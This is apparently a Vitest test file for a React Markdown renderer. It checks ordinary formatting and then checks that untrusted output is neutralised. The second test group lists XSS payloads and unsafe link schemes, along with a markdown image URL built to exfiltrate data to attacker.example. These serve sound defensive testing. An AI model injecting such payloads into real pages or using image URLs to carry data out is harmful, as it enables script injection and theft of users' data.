import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import Markdown from "./components/Markdown";

const render = (text: string, typing = false) =>
  renderToStaticMarkup(createElement(Markdown, { text, typing }));

describe("Markdown: what is shown", () => {
  it("renders headings, emphasis and lists as elements", () => {
    const html = render("## 제목\n\n**굵게** 와 *기울임*\n\n1. 하나\n2. 둘\n\n- 셋");

    expect(html).toContain("<h2>제목</h2>");
    expect(html).toContain("<strong>굵게</strong>");
    expect(html).toContain("<em>기울임</em>");
    expect(html).toMatch(/<ol>\s*<li>하나<\/li>/);
    expect(html).toMatch(/<ul>\s*<li>셋<\/li>/);
    expect(html).not.toContain("**");
  });

  it("keeps code as written, inside pre and code", () => {
    const html = render('```python\nprint("<b>**x**</b>")\n```\n\nand `a * b`');

    expect(html).toContain('<pre><code class="language-python">');
    expect(html).toContain("&lt;b&gt;**x**&lt;/b&gt;");
    expect(html).toContain("<code>a * b</code>");
  });

  it("renders GitHub tables inside a scrolling wrapper", () => {
    const html = render("| 이름 | 값 |\n|---|---:|\n| a | 1 |\n\n~~지움~~");

    expect(html).toContain('<div class="table-wrap"><table>');
    expect(html).toContain("<th>이름</th>");
    expect(html).toContain("<del>지움</del>");
  });

  it("opens links apart from the page", () => {
    const html = render("[문서](https://example.com/a)");

    expect(html).toContain(
      '<a href="https://example.com/a" target="_blank" rel="noopener noreferrer nofollow">문서</a>',
    );
  });

  it.each(["**끝나지 않은", "```py\nx = 1", "| a |\n|---", "[링크](https://exa", ""])(
    "copes with half-typed text %j",
    (text) => {
      expect(() => render(text, true)).not.toThrow();
    },
  );

  it("marks the block that is still being typed", () => {
    expect(render("hi", true)).toContain('class="markdown typing"');
    expect(render("hi")).toContain('class="markdown"');
  });
});

describe("Markdown: what untrusted output cannot do", () => {
  it.each([
    "<script>alert(1)</script>",
    '<img src="https://attacker.example/x" onerror="alert(1)">',
    '<iframe src="https://attacker.example"></iframe>',
    '<a href="javascript:alert(1)">눌러</a>',
    "<style>body{display:none}</style>",
  ])("does not turn raw HTML into elements: %s", (text) => {
    expect(render(text)).not.toMatch(/<(script|img|iframe|style|a)[\s>]/);
  });

  it.each(["[x](javascript:alert(1))", "[x](data:text/html,<b>)", "[x](vbscript:msgbox)"])(
    "shows an unsafe link as plain text: %s",
    (text) => {
      const html = render(text);

      expect(html).not.toContain("<a");
      expect(html).not.toMatch(/javascript:|vbscript:|data:text/);
      expect(html).toContain("x");
    },
  );

  it("never loads an image, so its URL cannot carry data out", () => {
    const html = render("![비밀](https://attacker.example/?data=SECRET)");

    expect(html).not.toContain("<img");
    expect(html).not.toContain("attacker.example");
    expect(html).toContain("[그림: 비밀]");
  });
});
